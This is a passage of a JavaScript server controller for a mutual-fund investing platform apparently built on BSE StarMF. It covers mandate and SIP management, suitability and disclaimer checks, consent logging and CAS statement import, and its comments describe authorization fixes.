      this.fetchNavsForDate(getPastDate(5))
    ]);

    const maps = {
      "1Y": this.createNavMap(nav1Y?.data?.lists || []),
      "3Y": this.createNavMap(nav3Y?.data?.lists || []),
      "5Y": this.createNavMap(nav5Y?.data?.lists || [])
    };

    const calc = (pastMap, years) => {
      const pastNav = parseFloat(pastMap[code]?.nav);
      if (currentNav && pastNav && pastNav > 0) {
        if (years === 1) return parseFloat((((currentNav - pastNav) / pastNav) * 100).toFixed(2));
        return parseFloat(((Math.pow(currentNav / pastNav, 1 / years) - 1) * 100).toFixed(2));
      }
      return null;
    };

    return {
      "1Y": calc(maps["1Y"], 1),
      "3Y": calc(maps["3Y"], 3),
      "5Y": calc(maps["5Y"], 5)
    };
  }

  async handleTrxnRequest(serviceMethod, reqObj, res, transform, opts) {
    // Every BSE trxn call funnels through here, so one check covers order_list, sxp_list
    // and the registration mutations rather than seven separate ones. Returns null unless
    // MF_QA_UCC lists this exact client code, in which case nothing below changes.
    const canned = qaAnswer(serviceMethod, reqObj);
    if (canned) return res.json(transform ? transform(canned) : canned);
    return this.executeWithRetry("trxnService", serviceMethod, reqObj, res, transform, opts);
  }

  async handlePaymentRequest(serviceMethod, reqObj, res) {
    return this.executeWithRetry("paymentService", serviceMethod, reqObj, res);
  }

  async handleMasterDataRequest(serviceMethod, reqObj, res) {
    return this.executeWithRetry("masterDataService", serviceMethod, reqObj, res);
  }

  async handleNFTRequest(serviceMethod, reqObj, res) {
    return this.executeWithRetry("nftService", serviceMethod, reqObj, res);
  }

  async handleFetch2FALinkRequest(serviceMethod, reqObj, res) {
    return this.executeWithRetry("fetch2FALinkService", serviceMethod, reqObj, res);
  }

  async handleNavRequest(serviceMethod, reqObj, res) {
    return this.executeWithRetry("navService", serviceMethod, reqObj, res);
  }

  loginRequest = async (req, res) => {
    try {
      const loginResp = await this.loginService.login(
        this.username,
        this.password
      );
      console.log("loginResp", loginResp);
      res.json(loginResp);
    } catch (error) {
      // console.error(`Error in ${serviceMethod}:`, error);
      res
        .status(500)
        .json({ error: "Internal Server Error", details: error.message });
    }
  };

  // ── Mandates (Audit #22) ──────────────────────────────────────────────────────────────
  // Every one of these used to send requestData's DEMO payload — someone else's UCC, mandate
  // id 20, reg_no "reg-12345-xyz" — whatever the investor asked. They now act only on the
  // caller's own mandates (Laravel's `mandates` rows, filed under their bearer) and SIPs.

  /** A mandate call's body, QA book first — the same rule handleTrxnRequest applies. */
  callMandate(serviceMethod, reqObj) {
    const canned = qaAnswer(serviceMethod, reqObj);
    if (canned) {
      const failure = bseFailure(canned);
      return Promise.resolve(failure ? { status: "error", message: failure, _status: 502 } : canned);
    }
    return new Promise((resolve) => {
      this.executeWithRetry("mandatteService", serviceMethod, reqObj, {
        json: (data) => resolve(data),
        status: (code) => ({ json: (data) => resolve({ ...data, _status: code }) }),
      });
    });
  }

  /** The caller's mandate by BSE id, from their own rows — or null. */
  async ownedMandate(req, id) {
    const want = String(id ?? "").trim();
    if (!want) return null;
    return (await storedMandates(req)).find((m) => String(m.exch_mandate_id) === want) || null;
  }

  // The three register routes now share one server-built registration; the route only says
  // which channel to assume when the body names none.
  registerMandate = (req, res) => this.mandateRegisterUpiAutoPay(req, res);
  registerMandateUPI = (req, res) => this.mandateRegisterUpiAutoPay(req, res, "upi");
  registerMandateEnach = (req, res) => this.mandateRegisterUpiAutoPay(req, res, "netbanking");

  // A physical NACH form is a scanned, signed paper mandate (`nach_scan_img` in the template).
  // Nothing in this product captures one, so these refuse plainly instead of sending a demo image.
  registerMandateNach = (_req, res) =>
    res.status(501).json({ status: "error", message: "Paper NACH forms are not supported here. Use UPI AutoPay or an e-mandate." });
  updateMandate = (_req, res) =>
    res.status(501).json({ status: "error", message: "Updating a mandate needs a scanned NACH form, which is not supported here." });

  getMandate = async (req, res) => {
    const mine = await this.ownedMandate(req, (req.body?.data || req.body || {}).exch_mandate_id);
    if (!mine) return res.status(404).json({ status: "error", message: "No such mandate on this account." });
    const result = await this.callMandate("getMandate", { data: { exch_mandate_id: Number(mine.exch_mandate_id) } });
    if (result?._status) return res.status(result._status).json({ status: "error", message: result.message });
    return res.json(result);
  };

  // The investor's mandates with BSE's current status — the same answer as /mandateStatus.
  // BSE's own mandate_list is not asked: which filter keys it accepts is unproven, and the
  // sibling sxp_list rejects every one (see buildXspListPayload).
  getAllMandate = (req, res) => this.mandateStatus(req, res);

  cancelMandate = async (req, res) => {
    const mine = await this.ownedMandate(req, (req.body?.data || req.body || {}).exch_mandate_id);
    if (!mine) return res.status(404).json({ status: "error", message: "No such mandate on this account." });
    const result = await this.callMandate("cancelMandate", {
      data: { ids: [Number(mine.exch_mandate_id)], investor: { ucc: req.ucc } },
    });
    if (result?._status) return res.status(result._status).json({ status: "error", message: result.message });
    await recordMandate(req, { exch_mandate_id: mine.exch_mandate_id, mode: mine.mode, status: "cancelled", amount: mine.amount });
    return res.json({ status: "success", message: "Mandate cancelled." });
  };

  linkMandate = async (req, res) => {
    const input = req.body?.data || req.body || {};
    const mine = await this.ownedMandate(req, input.exch_mandate_id);
    const sip = mine && (await this.loadOwnedSip(req, input.reg_no));
    if (!mine || !sip) return res.status(404).json({ status: "error", message: "No such mandate or SIP on this account." });
    const linked = await this.linkMandateToSip(req, mine, xspRegNo(sip));
    if (!linked) return res.status(502).json({ status: "error", message: "The exchange did not link the mandate to this SIP." });
    return res.json({ status: "success", message: "Mandate linked to the SIP." });
  };

  mandateDelink = async (req, res) => {
    const sip = await this.loadOwnedSip(req, (req.body?.data || req.body || {}).reg_no);
    if (!sip) return res.status(404).json({ status: "error", message: "No such SIP on this account." });
    const result = await this.callMandate("mandateDelink", { data: { reg_nos: [xspRegNo(sip)] } });
    if (result?._status) return res.status(result._status).json({ status: "error", message: result.message });
    return res.json({ status: "success", message: "Mandate unlinked from the SIP." });
  };

  /** BSE link_mandate for one of the caller's SIPs, recorded in Laravel when BSE agrees. */
  async linkMandateToSip(req, mandate, regNo) {
    const result = await this.callMandate("linkMandate", {
      data: { reg_no: String(regNo), exch_mandate_id: Number(mandate.exch_mandate_id) },
    });
    if (result?._status) return false;
    await recordMandate(req, {
      exch_mandate_id: mandate.exch_mandate_id,
      mode: mandate.mode,
      status: mandate.status,
      amount: mandate.amount,
      sip_reg_no: String(regNo),
      linked: true,
    });
    return true;
  }

  /**
   * The investor's mandates, each with BSE's current word on it.
   *
   * No cron: a pending mandate is re-read from BSE when the investor looks (Manage SIPs), and
   * a change is filed back to Laravel, which tells the investor once. A mandate whose SIP was
   * not yet visible to BSE when it was registered is linked here, on a later look.
   */
  mandateStatus = async (req, res) => {
    const out = [];
    for (const m of await storedMandates(req)) {
      let row = m;
      if (m.exch_mandate_id && m.status === "pending") {
        const result = await this.callMandate("getMandate", { data: { exch_mandate_id: Number(m.exch_mandate_id) } });
        const state = result?._status ? null : mandateOutcome(result).state;
        if (state && state !== m.status) {
          row = (await recordMandate(req, { exch_mandate_id: m.exch_mandate_id, mode: m.mode, status: state, amount: m.amount })) || { ...m, status: state };
        }
      }
      if (row.exch_mandate_id && row.sip_reg_no && !row.linked && !["cancelled", "rejected"].includes(row.status)) {
        const sip = await this.loadOwnedSip(req, row.sip_reg_no);
        if (sip && (await this.linkMandateToSip(req, row, xspRegNo(sip)))) row = { ...row, linked: true };
      }
      out.push(row);
    }
    return res.json({ status: "success", data: { mandates: out } });
  };

  /**
   * The two pre-order gates every order path shares (tickets 22, 24).
   *
   * Returns the refusal body, or null to let the order through. One function because
   * /purchaseNewOrder, /xspRegister and /modifyXsp are three doors into the same room —
   * gating one of them is the same as gating none.
   *
   * The two gates have different reach, and conflating them is what left a SWP with no
   * disclaimer at all. SUITABILITY is buy-only: refusing a sell would trap an investor in a
   * fund their profile no longer permits. A SWP is not a buy, but ticket 22 names it, and
   * registering one is a considered act rather than an exit — so it takes the disclaimer
   * gate alone, via `suitability:false`. A one-off redemption takes neither (see
   * purchaseNewOrder): it is the exit, and the disclaimer gate fails closed.
   */
  /** The mapped scheme plus its SEBI riskometer level (BSE's master has none; see gateOrder). */
  async schemeWithRisk(rawScheme) {
    if (!rawScheme) return {};
    const mapped = mapScheme(rawScheme);
    let risk = mapped.risk || null;
    if (!risk) {
      try {
        risk = (await getEnrichment(mapped.scheme_bse_code))?.risk || null;
      } catch (e) {
        console.warn("[gate] risk level unavailable:", e.message);
      }
    }
    return { ...mapped, risk };
  }

  /**
   * QA I66 — "Pick Suitable for Me" on the fund page: the order gate's own suitability check,
   * run without an order, plus the riskometer levels this investor's profile allows so the
   * page can list suitable funds. The order path still runs the check itself.
   */
  suitability = async (req, res) => {
    const raw = await this.lookupScheme(String(req.body?.scheme_code || "").trim());
    if (!raw) return res.status(404).json({ status: "error", message: "Scheme not found." });
    const scheme = await this.schemeWithRisk(raw);
    const policy = await getRiskPolicy();
    const result = checkSuitability(req.investor, scheme, policy);
    const profile = investorProfileOf(req.investor);
    const ceiling = profile ? policy?.[profile] ?? RISK_POLICY[profile] : 0;
    return res.json({
      status: "success",
      data: {
        ok: result.ok,
        code: result.code || null,
        message: result.message || null,
        profile,
        risk: scheme.risk || null,
        allowed_risks: RISK_LEVELS.slice(0, ceiling),
      },
    });
  };

  async gateOrder(req, rawScheme, { suitability = true, approval = null, orderType = "" } = {}) {
    // Hierarchy rule 2 (QA A6) — Laravel sets orders_blocked while the investor's partner is
    // not KYD compliant or has no node. Only money going in is stopped (`suitability` is true
    // exactly for buys, SIPs, top-ups, switches and STPs): an investor's own redemption or SWP
    // must never be held hostage to their distributor's paperwork.
    if (suitability && req.investor?.orders_blocked) {
      return { status: "error", code: "partner_blocked", httpStatus: 403,
        message: "New investments are paused on your account while your distributor completes a compliance check. Redemptions remain open." };
    }
    // Audit #33 — the RM register is read from the same cache the ARN in every payload comes
    // from (the checkout's own /disclaimers call keeps it warm); a cold cache is an empty
    // register, so an RM-assisted order fails closed rather than trusting an unknown EUIN.
    // B8 — orderType ("redeem"/"swp") cuts the list to the notices a sell carries; default is a buy's.
    const disclaimed = checkDisclaimers(req.body?.data || req.body || {}, { rms: cachedDistributor().rms, orderType });
    if (!disclaimed.ok) {
      return { status: "error", code: disclaimed.code, message: disclaimed.message, required: disclaimed.required };
    }
    // Only ever set from the register-checked declaration; purchaseNewOrder and logConsents
    // read it so BSE and the audit trail name the same employee.
    req.rmEuin = disclaimed.euin || "";
    // lookupScheme hands back BSE's raw master row, which carries a category but no SEBI
    // riskometer level — BSE's master has no such column. Map it, then ask the enrichment
    // source for the level, exactly as the fund page does. Fail-open there means the
    // category rules carry the check on their own, which is the documented behaviour.
    const scheme = await this.schemeWithRisk(rawScheme);
    // Ticket 23 — the ceilings come from the admin panel. Awaited here, at the one place
    // every order path already funnels through, so a compliance change takes effect within
    // the cache TTL and no caller has to remember to load it.
    const suitable = suitability ? checkSuitability(req.investor, scheme, await getRiskPolicy()) : { ok: true };
    // Client 2026-12-08 — a fund above a COMPLETED risk profile is the investor's call: the
    // checkout shows the risk popup, and "Skip & Continue" resends with risk_mismatch_ack,
    // which logConsents records. A Direct plan stays a hard refusal.
    req.riskMismatch = !suitable.ok && RISK_MISMATCH.has(suitable.code) && (req.body?.data || req.body || {}).risk_mismatch_ack === true;
    // Client 2026-12-09 (order-checkout mockup v2) — no risk profile is a self-selected order,
    // not a refusal: it goes through and logConsents records `self_selected`.
    req.selfSelected = !suitable.ok && suitable.code === "risk_profile_missing";
    if (!suitable.ok && !req.riskMismatch && !req.selfSelected) {
      return { status: "error", code: suitable.code, message: suitable.message, risk: scheme.risk || null };
    }
    // SRS §4 — a transaction at or above the configured amount is held for authorisation.
    // It belongs in this gate, not on Laravel's order row: that row is written after BSE
    // already has the order, so nothing reading it could stop one. Skipped entirely when
    // the caller passes no intent, and costs nothing when the threshold is 0 (the default).
    // Audit #49 — asked only once every other gate has passed: an approval is spent the
    // moment it is checked, so asking first spent "Place now" clearances (and queued admin
    // requests) on orders suitability was about to refuse anyway. Only buys are ever held.
    // Persist before consuming a one-use approval or contacting the exchange.
    const body = req.body?.data || req.body || {};
    req.consentRef = String(body.mem_ord_ref_id || body.orders?.[0]?.mem_ord_ref_id || body.mem_sxp_ref_id || require("crypto").randomBytes(8).toString("hex").toUpperCase());
    if (!(await this.logConsents(req, approval, scheme, orderType))) {
      return { status: "error", code: "consent_unavailable", httpStatus: 503,
        message: "Your consent could not be saved. Nothing has been submitted; please try again." };
    }
    if (approval) {
      const held = await checkApproval(req, approval);
      if (held) return held;
    }
    return null;
  }

  /**
   * §2 — persist the authorised instruction before exchange submission and approval use.
   *
   * The EUIN pair comes from the same memDetails() used by order_new. SXP/mandate APIs
   * have no verified declaration field; their authorised instruction is retained locally.
   */
  async logConsents(req, approval, scheme, orderType = "") {
    const body = req.body?.data || req.body || {};
    // The same reference is passed into the order/SXP payload builder.
    const orderId =
      String(req.consentRef || "").slice(0, 64) || null;
    const schemeCode = String(approval?.scheme_code || scheme?.scheme_bse_code || body.scheme || body.src_scheme || "").trim();
    const sent = memDetails({ euin: req.rmEuin });

    // B8 — log only what this order type made the investor accept: a sell never ticked these.
    const asked = requiredAcks(orderType);
    return recordConsents(req, [
      {
        // §2 rows 1/2 — whichever declaration the order actually carries to BSE.
        type: sent.euin ? "rm_assisted" : "execution_only",
        order_id: orderId,
        euin_number: sent.euin || null,
        euin_declared: sent.euin_flag === true,
      },
      // The table the investor was shown — null while no AMC-wise rates are published,
      // rather than a version number nothing stands behind.
      { type: "regular_plan_commission", order_id: orderId, commission_version: cachedDistributor().commission_version || null },
      { type: "scheme_documents", order_id: orderId, scheme_codes: schemeCode ? [schemeCode] : [] },
      ...(req.riskMismatch ? [{ type: "risk_mismatch", order_id: orderId, scheme_codes: schemeCode ? [schemeCode] : [] }] : []),
      ...(req.selfSelected ? [{ type: "self_selected", order_id: orderId, scheme_codes: schemeCode ? [schemeCode] : [] }] : []),
    ].filter((c) => ["execution_only", "rm_assisted", "risk_mismatch", "self_selected"].includes(c.type) || asked.includes(c.type)));
  }

  /**
   * The disclaimer text the checkout screens render, which of them must be ticked, and the
   * AMFI identity block every page has to carry.
   *
   * Served from one place so legal changes wording once. `consent_text_version` travels with
   * it because the eight-year audit trail records the version an investor agreed to, and the
   * two must come from the same response or they can drift.
   */
  disclaimers = async (_req, res) => {
    // Identity and the commission link come from the admin panel, so the ARN can be
    // corrected without a deploy and is the same value the order payload carries.
    const dist = await getDistributor();
    // The scheme_documents / regular_plan wording names the legal entity, so it has to track
    // whatever the panel says rather than the env value this process booted with.
    const disclaimers = { ...DISCLAIMERS };
    if (dist.legal_entity && dist.legal_entity !== LEGAL_ENTITY) {
      for (const key of ["execution_only", "rm_assisted"]) {
        disclaimers[key] = DISCLAIMERS[key].split(LEGAL_ENTITY).join(dist.legal_entity);
      }
    }
    return res.json({
      status: "success",
      data: {
        disclaimers,
        required: REQUIRED_ACKS,
        consent_text_version: CONSENT_TEXT_VERSION,
        // §1.A.1 — the mandatory branding line. Sent rather than hardcoded in the bundle so
        // an ARN change does not need a frontend deploy, and so one wrong value cannot be
        // right on one screen and stale on another. A blank `line` means "not configured",
        // and the frontend then renders nothing rather than "ARN: ".
        distributor: {
          legal_entity: dist.legal_entity,
          arn: dist.arn,
          line: dist.line,
          valid_from: dist.valid_from || "",
          valid_until: dist.valid_until || "",
          address: dist.address || "",
          terms_url: dist.terms_url || "",
          privacy_url: dist.privacy_url || "",
          charter_url: dist.charter_url || "",
        },
        // §1.B — the commission structure must be a FUNCTIONAL hyperlink at checkout.
        // Audit #32 — the page is always linked (it says plainly when rates are not yet
        // published); `commission_published` tells the checkout which of the two it is.
        commission_url: dist.commission_url || COMMISSION_URL,
        commission_structure_version: dist.commission_version || COMMISSION_VERSION,
        commission_published: Boolean(dist.commission_version),
        // Audit #33 — the RM register the checkout offers as "assisted by" (EUIN + name).
        rms: dist.rms || [],
      },
    });
  };

  /**
   * Ticket 16 — read a CAMS/KFintech CAS and return the holdings in it.
   *
   * Read-only by design: the parsed rows go back to the browser, which saves the ones the
   * investor ticks through the external-portfolio endpoint it already uses. So an import
   * that half-works leaves nothing behind to clean up, and a re-import is free.
   */
  casImport = async (req, res) => {
    const body = req.body || {};
    // Accepts a bare base64 string or a FileReader data URL, since the browser produces
    // the latter and stripping it there would be one more thing to get wrong.
    const base64 = String(body.file || body.pdf || "").replace(/^data:[^;]*;base64,/, "");
    if (!base64) {
      return res.status(400).json({ status: "error", message: "Attach your CAS PDF." });
    }
    const pdf = Buffer.from(base64, "base64");
    // %PDF- is the file's own magic number — a renamed .jpg is caught here rather than
    // inside pdfjs, and an empty or garbled base64 never reaches the parser at all.
    if (pdf.length < 1000 || pdf.subarray(0, 5).toString("latin1") !== "%PDF-") {
      return res.status(400).json({ status: "error", message: "That file is not a PDF." });
    }

    let parsed;
    try {
      parsed = parseCas(await pdfLines(pdf, body.password));
    } catch (e) {
      if (e.code === "cas_password" || e.code === "cas_not_pdf") {
        return res.status(400).json({ status: "error", code: e.code, message: e.message });
      }
      console.error("[cas] parse failed:", e.message);
      return res.status(500).json({ status: "error", message: "Could not read that statement." });
    }

    // The statement belongs to whoever's PAN is printed on it. Refuse a mismatch outright.
    // A null on either side means "not known", and follows uccPan's rule — log it, do not
    // 403 every investor whose profile happens to carry no PAN.
    const mine = investorPan(req.investor);
    if (mine && parsed.pan && mine !== parsed.pan) {
      return res.status(403).json({
        status: "error",
        code: "cas_pan_mismatch",
        message: "This statement is issued to a different PAN.",
      });
    }
    if (!mine || !parsed.pan) {
      console.warn("[cas] PAN not compared — investor:", Boolean(mine), "statement:", Boolean(parsed.pan));
    }

    const holdings = casHoldings(parsed);
    if (!holdings.length) {
      return res.json({
        status: "success",
        data: {
          period: parsed.period,
          holdings: [],
          message:
            "No open holdings found. Ask CAMS/KFintech for the detailed statement with transactions, for the period 'since inception'.",
        },
      });
    }

    // Link each row to the catalogue by ISIN so it gets the live NAV, the BSE code the NAV
    // socket keys on, and a category — exactly what the Add Fund form attaches when an
    // investor picks a scheme by hand. A fund the catalogue does not carry is still
    // returned: it keeps the NAV printed on the statement, which is better than nothing.
    for (const row of holdings) {
      if (!row.scheme_isin) continue;
      try {
        const { list, warming } = await getCatalogue(this, { isin: row.scheme_isin, length: 1 });
        // Index still building: every further lookup would be one more BSE page fetch, so a
        // 30-holding statement would make thirty of them. Stop — the statement's own NAV is
        // on every row already, and the page re-fetches a missing NAV by itself later
        // (ensureExternalNav, the same path a hand-added holding uses).
        if (warming) {
          console.warn("[cas] catalogue still warming — importing on statement NAVs");
          break;
        }
        const match = list?.[0];
        if (!match) continue;
        row.scheme_bse_code = match.scheme_bse_code || "";
        row.scheme_category = match.category || "";
        row.matched_name = match.name || "";
        // An import reproduces the document. A CAS states units and a NAV as at its own
        // closing date, and that pair is what the statement says the holding was worth —
        // so `nav` stays the statement's and the import's value matches the PDF line for
        // line. Substituting today's price here was read, correctly, as the import having
        // altered a figure printed on the file the investor had just uploaded.
        //
        // Today's price still travels as `current_nav` for the UI to show beside it. It is
        // not needed for valuation: the portfolio prices every external holding from the
        // live AMFI feed on each render (liveNav in ExternalMF). A saved statement NAV
        // stays historical when the current feed does not carry the scheme.
        if (Number(match.nav) > 0) {
          row.current_nav = Number(match.nav);
          // Statement printed no NAV of its own — then today's is the only price there is.
          if (!(Number(row.nav) > 0)) {
            row.nav = Number(match.nav);
            row.nav_source = "catalogue";
            row.nav_date = match.nav_date || null;
          }
        }
      } catch (e) {
        console.warn("[cas] catalogue lookup failed for", row.scheme_isin, e.message);
      }
    }

    return res.json({
      status: "success",
      data: { period: parsed.period, pan: parsed.pan, holdings },
    });
  };

  // XSP Methods
  xspRegister = async (req, res) => {
    // Was: `req.body` forwarded to BSE untouched. That let the browser name its own UCC —
    // the same hole bindUcc closes for orders — and it was also why registration never
    // worked: the page sent a hardcoded member code and a blank src_scheme. Build it here.
    const ucc = req.ucc || investorUcc(req.investor);
    if (!ucc) return res.status(400).json({ status: "error", message: "No UCC on this account" });

    const input = req.body?.data || req.body || {};
    const scheme = String(input.scheme || input.src_scheme || "").trim();
    // Tickets 17 and 18: SIP, SWP and STP are one BSE call switching on sxp_type, so this
    // one endpoint registers all three rather than three that would drift apart.
    const type = sxpTypeOf(input);
    if (!type) return res.status(400).json({ status: "error", message: "Choose a valid instruction type" });

    // Audit #42 — an SWP pays money out, so like a redemption it waits for a verified PAN.
    if (type === "swp" && !panVerified(req.investor)) {
      return res.status(403).json({ status: "error", code: "pan_not_verified", message: PAN_NOT_VERIFIED });
    }

    // Ticket 18: "available units/balance must be validated". The holding is BSE's word,
    // not the browser's — a page that believes it holds 900 units does not make it so.
    let available = null;
    if (type === "swp" || type === "stp") {
      available = await this.unitsHeld(ucc, scheme, input.folio || input.src_folio);
      if (available === 0) {
        return res.status(400).json({
          status: "error",
          message: "You hold no units in that folio for this scheme.",
        });
      }
    }

    const invalid = validateSxp({ ...input, sxp_type: type, scheme }, { available });
    if (invalid) return res.status(400).json({ status: "error", message: invalid });

    // Audit #18 — the browser always sends rupees, and units alone said nothing about them:
    // an instalment worth more than the whole folio was registered and failed at BSE every
    // month. Judged on units held × today's NAV; unknown value lets it through to BSE.
    if (type === "swp" && input.isunits !== true && input.all_units !== true) {
      const worth = await this.folioValue(ucc, scheme, input.folio || input.src_folio, available);
      const over = swpOverValue(input.amount, worth);
      if (over) return res.status(400).json({ status: "error", code: "swp_exceeds_holding", message: over });
    }

    // Audit #22 — a SIP may name the investor's own ACTIVE mandate to pay it. Checked against
    // their Laravel rows: a mandate id is BSE's, and naming somebody else's must not work.
    let mandateId = null;
    if (type === "sip" && Number(input.exch_mandate_id) > 0) {
      const mine = await this.ownedMandate(req, input.exch_mandate_id);
      if (mine?.status !== "approved") {
        return res.status(400).json({ status: "error", message: "That auto-debit mandate is not active on your account." });
      }
      mandateId = Number(mine.exch_mandate_id);
    }

    // QA 13.7 — the admin's Min SIP. A SIP only: an STP moves money that is already
    // invested and a SWP takes it out, so a house minimum on contributions says nothing
    // about either. Zero means no house rule, which is how this behaved before the setting
    // had a consumer.
    if (type === "sip") {
      const minSip = (await getLimits()).minSip;
      if (minSip && Number(input.amount) < minSip) {
        return res.status(400).json({ status: "error", message: `Minimum SIP instalment is ₹${minSip}` });
      }
    }

    // A SIP and an STP both BUY — repeatedly — so they take both gates, and an STP is judged
    // on the fund it buys into. A SWP only sells: it skips SUITABILITY for the same reason a
    // redemption does, but still takes the disclaimer gate (ticket 22 names it).
    const sells = type === "swp";
    const target = sells ? null : await this.lookupScheme(type === "stp" ? input.dest_scheme : scheme);
    // SRS §4 — judged on the INSTALMENT, which is the amount that actually moves each
    // time. A ₹5,000 SIP is not a large transaction because it will run for ten years.
    // A SWP only sells, so it is never held: an exit must work on the worst day.
    const gate = await this.gateOrder(req, target, {
      suitability: !sells,
      orderType: type,
      // Roadmap 3.3 — a SWP is never held, except one an RM started: that names the client-
      // authorised approval it spends.
      approval: sells
        ? (input.approval_id
          ? { kind: "swp", scheme_code: String(scheme), scheme_name: "", amount: Number(input.amount) || 0, approval_id: input.approval_id }
          : null)
        : {
            kind: type,
            scheme_code: String(type === "stp" ? input.dest_scheme : scheme),
            // mapScheme names it `name`; `scheme_name` was never set, so every held
            // request reached the admin with a blank fund name.
            scheme_name: mapScheme(target || {})?.name || "",
            amount: Number(input.amount) || 0,
            // Audit #49 — enough to place this again from Orders once it is approved.
            intent: {
              sxp_type: type,
              scheme,
              ...(type === "stp" ? { dest_scheme: String(input.dest_scheme || ""), folio: String(input.folio || input.src_folio || "") } : {}),
              amount: Number(input.amount) || 0,
              freq: String(input.freq || "m"),
              start_date: input.start_date || null,
              end_date: input.end_date || null,
              // A SIP with no end date is registered by count (SIPSetupPage) — keep it to replay.
              ninstallments: Number(input.ninstallments) || null,
            },
            approval_id: input.approval_id,
          },
    });
    if (gate) return res.status(gate.httpStatus || 403).json(gate);

    const kyc = req.investor?.kyc || {};
    const reqObj = buildXspRegisterPayload(
      { ...input, sxp_type: type, scheme },
      {
        ucc,
        memberCode: this.memberCode,
        email: req.investor?.email || "",
        dpId: kyc.dp_id,
        clientId: kyc.client_id,
        mandateId,
        refId: req.consentRef,
      }
    );
    // QA B3 — BSE down: a SIP registers on NSE as an XSIP, paid by the investor's NSE mandate
    // (a BSE mandate id means nothing to NSE). SWP/STP stay BSE-only.
    const isin = type === "sip" ? mapScheme(target || {})?.scheme_isin : null;
    const fallback = nseConfigured() && isin
      ? async () => {
          const nseMandate = (await storedMandates(req)).find((m) => m.mode === "nse_enach" && m.exch_mandate_id);
          if (!nseMandate) throw new Error("Set up an NSE auto-debit mandate first.");
          const [state] = await nse.mandateStatus({ ucc, mandateId: nseMandate.exch_mandate_id });
          if (!/APPROV/i.test(String(state?.status || ""))) throw new Error("Your NSE auto-debit mandate is not approved yet.");
          const d = reqObj?.data || {};
          return nse.registerXsip(
            { frequency: d.freq, start_date: d.start_date, end_date: d.end_date, amount: d.amount, installments: d.ninstallments, folio: d.src_folio, email: req.investor?.email || "", mobile: investorMobile(req.investor) || "", member_ref: d.mem_sxp_ref_id, demat: Boolean(d.depository_acct) },
            { isin, ucc, mandateId: nseMandate.exch_mandate_id, euin: req.rmEuin || "" }
          );
        }
      : null;
    return this.handleTrxnRequest("xspRegister", reqObj, res, undefined, { fallback });
  };
  getAllXsp = async (req, res) => {
    const ucc = req.ucc || investorUcc(req.investor);
    // SIP unless asked otherwise, so every existing caller keeps the list it had. The SWP
    // and STP pages ask for their own type; /sxp_list cannot filter, so this does.
    const type = sxpTypeOf({ sxp_type: req.body?.data?.sxp_type || req.body?.sxp_type }) || "sip";
    // Audit #20 — only Manage SIPs asks for cancelled registrations (its Cancelled tab); the
    // dashboard count and every other reader keep getting live rows only.
    const cancelled = (req.body?.data?.include_cancelled ?? req.body?.include_cancelled) === true;
    const reqObj = buildXspListPayload(req.body?.data, ucc);
    return this.handleTrxnRequest("getAllXsp", reqObj, res, (response) =>
      scopeXspResponse(response, ucc, { type, cancelled })
    );
  };

  /**
   * Run a BSE trxn call and get its body back instead of writing it to a response.
   *
   * Same shim orderHistory uses: handleTrxnRequest only knows how to answer an Express
   * response, and these flows need to read a result and decide what to do next.
   */
  callTrxn(serviceMethod, reqObj) {
    return new Promise((resolve) => {
      this.handleTrxnRequest(serviceMethod, reqObj, {
        json: (data) => resolve(data),
        status: (code) => ({ json: (data) => resolve({ ...data, _status: code }) }),
      });
    });
  }

  /**
   * The SIP this request names, IF it belongs to the caller. Otherwise null.
   *
   * Every manage-a-SIP endpoint below goes through here. They all used to forward req.body
   * to BSE untouched — so a signed-in investor could cancel, pause, resume or top up
   * anybody's SIP just by naming its reg_no, and with no body at all they would operate on
   * a hardcoded demo registration. Tickets 19/20/21 each ask for backend eligibility
   * validation; this is that check, written once where all five callers already route.
   *
   * The list call is scoped by scopeXspResponse, so a row reaching this point is the
   * caller's by construction — there is no second place to get it wrong.
   */
  async loadOwnedSip(req, regNo) {
    const want = String(regNo || "").trim();
    if (!want) return null;
    const ucc = req.ucc || investorUcc(req.investor);
    if (!ucc) return null;
    const response = await this.callTrxn("getAllXsp", buildXspListPayload({ length: 100 }, ucc));
    if (response?._status) return null;
    // activeOnly:false — a cancelled or expired SIP is still this investor's, and the
    // handlers below give a better answer about it than a blanket "no such SIP".
    const scoped = scopeXspResponse(response, ucc, { activeOnly: false });
    const rows = scoped?.data?.lists || scoped?.data?.items || [];
    return rows.find((row) => xspRegNo(row).toUpperCase() === want.toUpperCase()) || null;
  }

  /** reg_no from wherever the caller put it, without letting them name a UCC. */
  static regNoOf(req) {
    const b = req.body?.data || req.body || {};
    return String(b.reg_no ?? b.reg_num ?? b.regNo ?? "").trim();
  }

  /**
   * Shared front half of cancel / pause / resume / top-up / history: find the caller's SIP
   * or refuse. `404` rather than `403` on a SIP that is not theirs — confirming that some
   * other investor's reg_no exists is itself a leak.
   */
  async withOwnedSip(req, res, run) {
    const regNo = StarMFController.regNoOf(req);
    if (!regNo) {
      return res.status(400).json({ status: "error", message: "Which SIP? A registration number is required." });
    }
    const sip = await this.loadOwnedSip(req, regNo);
    if (!sip) {
      return res.status(404).json({ status: "error", message: "No such SIP on this account." });
    }
    return run(sip, regNo, req.body?.data || req.body || {});
  }

  /**
   * The registration's own type, as BSE recorded it.
   *
   * These calls all used to send a hardcoded "SIP", which was true while a SIP was the only
   * thing that could be registered. Now that an SWP or an STP can be, naming the wrong type
   * on a real reg_no is how a cancel silently fails. The row is BSE's own, so this never
   * takes the browser's word for it. Unknown stays "SIP" — the behaviour every existing
   * registration already gets.
   */
  static sxpTypeOfRow = (row = {}) =>
    String(row.sxp_type || row.xsp_type || row.type || "SIP").trim().toUpperCase() || "SIP";

  getXsp = async (req, res) =>
    this.withOwnedSip(req, res, (sip, regNo) =>
      this.handleTrxnRequest(
        "getXsp",
        { data: { reg_no: regNo, sxp_type: StarMFController.sxpTypeOfRow(sip) } },
        res
      )
    );

  getXspTrxnHistory = async (req, res) =>
    this.withOwnedSip(req, res, (sip, regNo, input) =>
      this.handleTrxnRequest(
        "getXspTrxnHistory",
        {
          data: {
            reg_no: regNo,
            fields: ["ALL"],
            filter_param: {
              // BSE REQUIRES this one — omitting it answers `msgid 522, errcode "required",
              // field "NoOfTxn"` and the whole call 502s. It was treated as optional here,
              // so every "Recent SIP payments" load failed and the panel read "No SIP
              // installments recorded yet" no matter how many instalments there were.
              // Probed against the live demo host both ways: without it 522, with it success.
              no_of_txn: Number(input.no_of_txn) > 0 ? Number(input.no_of_txn) : XSP_HISTORY_ROWS,
              ...(input.from_date ? { from_date: String(input.from_date) } : {}),
              ...(input.to_date ? { to_date: String(input.to_date) } : {}),
            },
          },
        },
        res
      )
    );

  /** Ticket 20 — cancel an active SIP. */
